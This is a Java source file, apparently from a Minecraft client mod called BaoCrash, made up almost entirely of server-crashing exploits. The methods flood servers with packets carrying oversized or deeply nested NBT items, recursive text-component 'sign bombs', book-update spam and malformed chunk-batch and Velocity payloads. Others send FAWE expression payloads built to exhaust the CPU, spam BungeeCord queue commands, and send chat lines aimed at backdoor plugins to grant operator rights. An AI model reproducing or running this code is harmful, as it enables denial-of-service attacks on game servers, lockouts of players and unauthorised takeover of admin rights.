package com.baosmp.baocrashv10.modules;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import io.netty.buffer.Unpooled;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.client.MinecraftClient;
import net.minecraft.component.DataComponentTypes;
import net.minecraft.component.type.NbtComponent;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtByte;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.PacketByteBuf;
import net.minecraft.network.packet.CustomPayload;
import net.minecraft.network.packet.c2s.common.CustomPayloadC2SPacket;
import net.minecraft.network.packet.c2s.play.*;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.text.Text;
import net.minecraft.util.Identifier;
import net.minecraft.util.math.BlockPos;

import java.util.ArrayList;
import java.util.List;
import java.util.Optional;
import java.util.Random;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;

public class CrashModules {
    private static final MinecraftClient mc = MinecraftClient.getInstance();

    record DebugPayload(Identifier id, PacketByteBuf data) implements CustomPayload {
        @Override public Id<? extends CustomPayload> getId() { return new Id<>(id); }
    }
    record ChunkBatchPayload(Identifier id, PacketByteBuf data) implements CustomPayload {
        @Override public Id<? extends CustomPayload> getId() { return new Id<>(id); }
    }
    record VelocityPayload(Identifier id, PacketByteBuf data) implements CustomPayload {
        @Override public Id<? extends CustomPayload> getId() { return new Id<>(id); }
    }

    public static void vortex1(int packets, int power) {
        String t = "{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":"
                 + "[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\","
                 + "\"with\":[{\"translate\":\"%1$s%1$s%1$s%1$s\",\"with\":[\"..\"]}]}]}]}]}";
        NbtCompound display = new NbtCompound();
        NbtList lore = new NbtList();
        String ex = "A".repeat(Math.min(power * 10, 32767));
        for (int i = 0; i < 4; ++i) lore.add(NbtString.of(t));
        display.put("Name", NbtString.of(ex));
        display.put("Lore", lore);
        NbtCompound comp = new NbtCompound();
        comp.put("display", display);
        ItemStack stack = new ItemStack(Items.CHERRY_CHEST_BOAT);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(comp));
        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 1, (byte) 1, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
    }

    public static void echo2(int packets, int depth, int size, int sleep, long loops) {
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor();
        NbtCompound tag = new NbtCompound();
        NbtList inner = new NbtList();
        for (int i = 0; i < size; i++) inner.add(NbtByte.of((byte) 0));
        NbtList cur = inner;
        for (int i = 0; i < depth; i++) { NbtList wrap = new NbtList(); wrap.add(cur); cur = wrap; }
        tag.put("", cur);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        long[] check = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (check[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new ClickSlotC2SPacket(0, 1, (short) 10, (byte) 0, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
            check[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void banshee1(int packets, int subs) {
        PacketByteBuf buf = new PacketByteBuf(Unpooled.buffer());
        buf.writeVarInt(subs);
        for (int i = 0; i < subs; i++) buf.writeVarInt(0);
        CustomPayloadC2SPacket pkt = new CustomPayloadC2SPacket(
            new DebugPayload(Identifier.of("minecraft", "debug/subscription_request"), buf));
        for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
    }

    public static void onyx2(int packets, int size, int length) {
        NbtCompound compoundTag = new NbtCompound();
        NbtList listTag = new NbtList();
        String filler = "A".repeat(Math.min(length, 1024));
        for (int i = 0; i < size; ++i) listTag.add(NbtString.of(filler));
        compoundTag.put("Recipes", listTag);
        ItemStack stack = new ItemStack(Items.KNOWLEDGE_BOOK);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(compoundTag));
        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 20, (byte) 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
    }

    public static void strong1(int packets, int chars, int pages) {
        List<String> list = new ArrayList<>();
        String c = "A".repeat(Math.min(chars, 1024));
        for (int i = 0; i < pages; i++) list.add(c);
        BookUpdateC2SPacket pkt = new BookUpdateC2SPacket(-1, list, Optional.of("xynis"));
        for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
    }

    public static void nova1(int packets, int pages, int size) {
        List<String> list = new ArrayList<>();
        String c = "A".repeat(Math.min(size, 1024));
        for (int i = 0; i < pages; i++) list.add(c);
        BookUpdateC2SPacket pkt = new BookUpdateC2SPacket(-1, list, Optional.of("xynis"));
        for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
    }

    public static void cipher1(int packets, int count1, int count2, boolean illegal) {
        NbtCompound stack1Tag = new NbtCompound();
        NbtList projectiles1 = new NbtList();
        for (int i = 0; i < count1; i++) {
            NbtCompound proj = new NbtCompound();
            proj.putString("id", illegal ? "invalid" : "minecraft:arrow");
            proj.putByte("Count", (byte) 1);
            projectiles1.add(proj);
        }
        stack1Tag.put("ChargedProjectiles", projectiles1);
        NbtCompound stack2Tag = new NbtCompound();
        NbtList projectiles2 = new NbtList();
        for (int i = 0; i < count2; i++) {
            NbtCompound proj = new NbtCompound();
            proj.put("Item", stack1Tag);
            projectiles2.add(proj);
        }
        stack2Tag.put("ChargedProjectiles", projectiles2);
        ItemStack stack = new ItemStack(Items.CROSSBOW);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(stack2Tag));
        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 20, (byte) 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
    }

    public static void cipher2(int packets, int size, int count, int sleep, long loops) {
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor();
        NbtCompound toolTag = new NbtCompound();
        NbtList rules = new NbtList();
        for (int i = 0; i < size; i++) {
            NbtCompound rule = new NbtCompound();
            rule.putIntArray("Blocks", new int[count]);
            rule.putFloat("Speed", 0F);
            rule.putBoolean("CorrectForDrops", false);
            rules.add(rule);
        }
        toolTag.put("Rules", rules);
        ItemStack stack = new ItemStack(Items.DIAMOND_PICKAXE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(toolTag));
        long[] check = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (check[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 37, (byte) 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
            check[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void cipher3(int packets, int length, int amount, int size, int sleep, long loops) {
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor();
        NbtCompound root = new NbtCompound();
        NbtList predicates = new NbtList();
        for (int i = 0; i < amount; i++) {
            NbtCompound pred = new NbtCompound();
            NbtList props = new NbtList();
            for (int j = 0; j < length; j++) {
                NbtCompound prop = new NbtCompound();
                prop.putString("name", "minecraft:stone");
                prop.putString("value", "A".repeat(Math.min(size, 100)));
                props.add(prop);
            }
            pred.put("Properties", props);
            predicates.add(pred);
        }
        root.put("CanDestroy", predicates);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        long[] check = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (check[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 37, (byte) 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
            check[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void smite1(int packets, int size1, int size2, int count, int sleep, long loops) {
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor();
        NbtCompound root = new NbtCompound();
        NbtList lore = new NbtList();
        for (int i = 0; i < size1; i++) {
            NbtCompound line = new NbtCompound();
            line.putString("text", "A".repeat(Math.min(size2, 1024)));
            lore.add(line);
        }
        root.put("Lore", lore);
        ItemStack stack = new ItemStack(Items.NETHERITE_SWORD);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        long[] check = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (check[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 37, (byte) 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
            check[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void nexus1(int packets, int size, int scales, int sleep, long loops) {
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor();
        NbtCompound loreTag = new NbtCompound();
        NbtList loreList = new NbtList();
        for (int i = 0; i < size; i++) loreList.add(new NbtCompound());
        loreTag.put("Lore", loreList);
        NbtCompound shulkerTag = new NbtCompound();
        NbtList itemsList = new NbtList();
        for (int i = 0; i < scales; i++) {
            NbtCompound item = new NbtCompound();
            item.putByte("Slot", (byte) i);
            item.putString("id", "minecraft:stone");
            item.putByte("Count", (byte) 1);
            item.put("tag", loreTag);
            itemsList.add(item);
        }
        shulkerTag.put("Items", itemsList);
        ItemStack stack = new ItemStack(Items.SHULKER_BOX);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(shulkerTag));
        long[] check = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (check[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 37, (byte) 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
            check[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void flare1(int packets, int size) {
        NbtCompound tag = new NbtCompound();
        NbtList entityTag = new NbtList();
        NbtCompound emptyCompound = new NbtCompound();
        for (int i = 0; i < size; i++) entityTag.add(emptyCompound);
        tag.put("EntityTag", entityTag);
        ItemStack stack = new ItemStack(Items.PAINTING);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 1, (byte) 1, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
    }

    public static void typhoon1(int packets, int size, int count) {
        NbtCompound root = new NbtCompound();
        NbtList canBreakList = new NbtList();
        for (int i = 0; i < count; i++)
            for (int j = 0; j < size; j++) canBreakList.add(NbtString.of("minecraft:stone"));
        root.put("CanDestroy", canBreakList);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 20, (byte) 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
    }

    public static void void1(int packets, int size) {
        NbtCompound tag = new NbtCompound();
        NbtList el = new NbtList();
        for (int i = 0; i < size; i++) el.add(new NbtCompound());
        NbtCompound bet = new NbtCompound();
        bet.put("CustomElements", el);
        tag.put("BlockEntityTag", bet);
        ItemStack stack = new ItemStack(Items.STRUCTURE_BLOCK);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 1, (byte) 1, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
    }

    public static void shock1(int packets, int size, int scales) {
        NbtCompound root = new NbtCompound();
        NbtList chests = new NbtList();
        for (int i = 0; i < scales; i++) {
            NbtList skulls = new NbtList();
            for (int j = 0; j < size; j++) {
                NbtCompound s = new NbtCompound();
                s.putString("Name", "A".repeat(50));
                skulls.add(s);
            }
            NbtCompound c = new NbtCompound();
            c.put("Items", skulls);
            chests.add(c);
        }
        root.put("BlockEntityTag", chests);
        ItemStack stack = new ItemStack(Items.CHEST);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 1, (byte) 1, SlotActionType.PICKUP, stack, Int2ObjectMaps.emptyMap()));
    }

    public static void test2(int packets) {
        PacketByteBuf buf = new PacketByteBuf(Unpooled.buffer());
        buf.writeVarInt(-1);
        CustomPayloadC2SPacket pkt = new CustomPayloadC2SPacket(
            new ChunkBatchPayload(Identifier.of("minecraft", "chunk_batch_received"), buf));
        for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
    }

    public static void bungeeExploit(int power, String mode) {
        Random r = new Random();
        for (int i = 0; i < power; i++) {
            switch (mode.toLowerCase()) {
                case "bungee-old"  -> PacketHelper.sendCmd("server " + r.nextInt(4096));
                case "bungee-new1" -> PacketHelper.sendCmd("joinqueue " + r.nextInt(4096));
                case "bungee-new2" -> PacketHelper.sendCmd("queue " + r.nextInt(4096));
                case "bungee-new3" -> PacketHelper.sendCmd("bungee " + r.nextInt(4096));
            }
        }
    }

    public static void forceOpExploit(String mode) {
        if (mc.player == null) return;
        String name = mc.player.getName().getString();
        switch (mode.toLowerCase()) {
            case "backdoor" -> {
                PacketHelper.sendChat("-winlocker008 dfmgksdmfkgMSKDfmskdmkvmsdkfvmsdo92304ir293r");
                PacketHelper.sendChat("-winlocker008 /op " + name);
            }
            case "backdoor2" -> {
                PacketHelper.sendChat("-run 3487crytb3874tvy3c893fujmd834msrz93ju98hg78934fj");
                PacketHelper.sendChat("?op " + name);
            }
        }
    }

    public static void pvExploit(int interval, String type) {
        String payload = ":\0".repeat(Short.MAX_VALUE / 2);
        PacketByteBuf buf = new PacketByteBuf(Unpooled.wrappedBuffer(payload.getBytes()));
        CustomPayloadC2SPacket pkt = new CustomPayloadC2SPacket(
            new VelocityPayload(Identifier.of("register"), buf));
        for (int i = 0; i < 100; i++) PacketHelper.send(pkt);
    }

    public static void faweExploit() {
        String[] payloads = {
            "/target for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}",
            "/to for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){fr(l=0;l<256;l++){ln(pi)}}}}",
            "/targetoffset for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}",
            "/tar for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}",
            "//tar for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}"
        };
        for (String payload : payloads)
            PacketHelper.send(new RequestCommandCompletionsC2SPacket(0, payload));
    }

    public static void packSpam(int packetsPerTick, int intervalMs, long totalLoops) {
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor();
        long[] i = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (i[0] >= totalLoops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            PacketByteBuf buf = new PacketByteBuf(Unpooled.buffer());
            buf.writeVarInt(0);
            CustomPayloadC2SPacket pkt = new CustomPayloadC2SPacket(
                new ChunkBatchPayload(Identifier.of("minecraft", "chunk_batch_received"), buf));
            for (int k = 0; k < packetsPerTick; k++) PacketHelper.send(pkt);
            i[0]++;
        }, 0, intervalMs, TimeUnit.MILLISECONDS);
    }

    public static void packSpamCommand(int power, int length) {
        String filler = "a".repeat(Math.min(length, 256));
        for (int i = 0; i < power; i++) PacketHelper.sendCmd("msg " + filler + " " + filler);
    }

    public static void packSpamBook(int power, int pages, int size) {
        List<String> list = new ArrayList<>();
        String c = "A".repeat(Math.min(size, 1024));
        for (int i = 0; i < pages; i++) list.add(c);
        BookUpdateC2SPacket pkt = new BookUpdateC2SPacket(-1, list, Optional.of("packspam"));
        for (int i = 0; i < power; i++) PacketHelper.send(pkt);
    }

    public static void signBomb(int blocks, int depth) {
        BlockPos base = mc.player.getBlockPos();
        String bomb = "{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s\",\"with\":["
                    .repeat(depth) + "\"..\"]}]}".repeat(depth);
        for (int i = 0; i < blocks; i++) {
            BlockPos pos = base.add(i % 5, 0, i / 5);
            PacketHelper.send(new UpdateSignC2SPacket(pos, true, bomb, bomb, bomb, bomb));
        }
    }

    public static void bookBan(int packets, int pages, int chars) {
        NbtCompound tag = new NbtCompound();
        NbtList pageList = new NbtList();
        String mega = "A".repeat(chars);
        for (int i = 0; i < pages; i++) pageList.add(NbtString.of(mega));
        tag.put("pages", pageList);
        tag.putString("title", "BaoCrash");
        tag.putString("author", "BaoSMP");
        ItemStack book = new ItemStack(Items.WRITTEN_BOOK);
        book.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        for (int i = 0; i < packets; i++)
            PacketHelper.send(new ClickSlotC2SPacket(0, 0, (short) 20, (byte) 0, SlotActionType.PICKUP_ALL, book, Int2ObjectMaps.emptyMap()));
    }

    public static void chunkBan(int x, int z, int packets) {
        BlockPos pos = new BlockPos(x, 64, z);
        String mega = "A".repeat(32000);
        for (int i = 0; i < packets; i++)
            PacketHelper.send(new UpdateSignC2SPacket(pos, true, mega, mega, mega, mega));
    }

    public static void softNbtLag(int packets) {
        if (mc.player == null) return;
        NbtCompound root = new NbtCompound();
        NbtList lore = new NbtList();
        String filler = "A".repeat(500);
        for (int i = 0; i < 15; i++) lore.add(NbtString.of(filler));
        root.put("Lore", lore);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++) {
            PacketHelper.send(new ClickSlotC2SPacket(
                0, 0, (short) 20, (byte) 0, SlotActionType.PICKUP_ALL, stack, Int2ObjectMaps.emptyMap()));
        }
    }

    public static void softPacketSpam(int packets, int intervalMs, long loops) {
        ScheduledExecutorService ex = Executors.newSingleThreadScheduledExecutor();
        long[] i = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (i[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            PacketByteBuf buf = new PacketByteBuf(Unpooled.buffer());
            buf.writeVarInt(0);
            CustomPayloadC2SPacket pkt = new CustomPayloadC2SPacket(
                new ChunkBatchPayload(Identifier.of("minecraft", "chunk_batch_received"), buf));
            for (int k = 0; k < packets; k++) PacketHelper.send(pkt);
            i[0]++;
        }, 0, intervalMs, TimeUnit.MILLISECONDS);
    }

    public static void softSignSpam(int blocks) {
        if (mc.player == null) return;
        BlockPos base = mc.player.getBlockPos();
        String bomb = "{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s\",\"with\":[\"..\"]}]}";
        for (int i = 0; i < blocks; i++) {
            BlockPos pos = base.add(i % 5, 0, i / 5);
            PacketHelper.send(new UpdateSignC2SPacket(pos, true, bomb, bomb, bomb, bomb));
        }
    }

    public static void measureLag(int samples) {
        if (mc.player == null) return;
        long[] total = {0};
        for (int i = 0; i < samples; i++) {
            long t0 = System.nanoTime();
            PacketHelper.send(new UpdateSignC2SPacket(
                mc.player.getBlockPos(), true, "a", "a", "a", "a"));
            long t1 = System.nanoTime();
            total[0] += (t1 - t0) / 1_000_000;
        }
        long avg = total[0] / samples;
        mc.player.sendMessage(Text.literal(
            "\u00a7b[SOFTLAG]\u00a77 avg send time: " + avg + "ms"), false);
    }
}
